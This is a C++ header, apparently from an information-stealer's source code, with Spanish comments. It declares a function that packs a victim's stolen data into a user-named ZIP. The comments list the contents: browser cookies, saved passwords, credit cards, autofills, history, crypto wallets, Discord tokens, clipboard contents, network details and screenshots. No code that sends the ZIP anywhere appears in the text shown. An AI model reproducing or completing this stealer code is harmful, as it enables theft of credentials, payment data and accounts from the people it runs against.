#pragma once
#include <string>
#include <vector>
#include "browser.h"
#include "screenshot.h"
#include "dtoken.h"

struct SysData;
struct Geo;

struct Package {
    std::string zipName;          // "[usuario].zip"
    std::vector<uint8_t> data;    // ZIP (metodo stored)
};

// Construye el zip final:
//   Browsers/<nav>/{Cookies.txt,Passwords.txt,CCs.txt,Autofills.txt,History.txt,
//                    Downloads.txt,Bookmarks.txt,Cookies/<host>.txt,Wallets/*}
//   Discord/Tokens.txt
//   Clipboard.txt, Network.txt, screen-*.png (raiz)
Package BuildPackage(const SysData& sys, const std::string& spark,
                     const std::string& clip, const std::vector<Shot>& shots,
                     const std::vector<DiscordHit>& hits, const BrowserOut& brow);

std::string SafeName(const std::string& s);
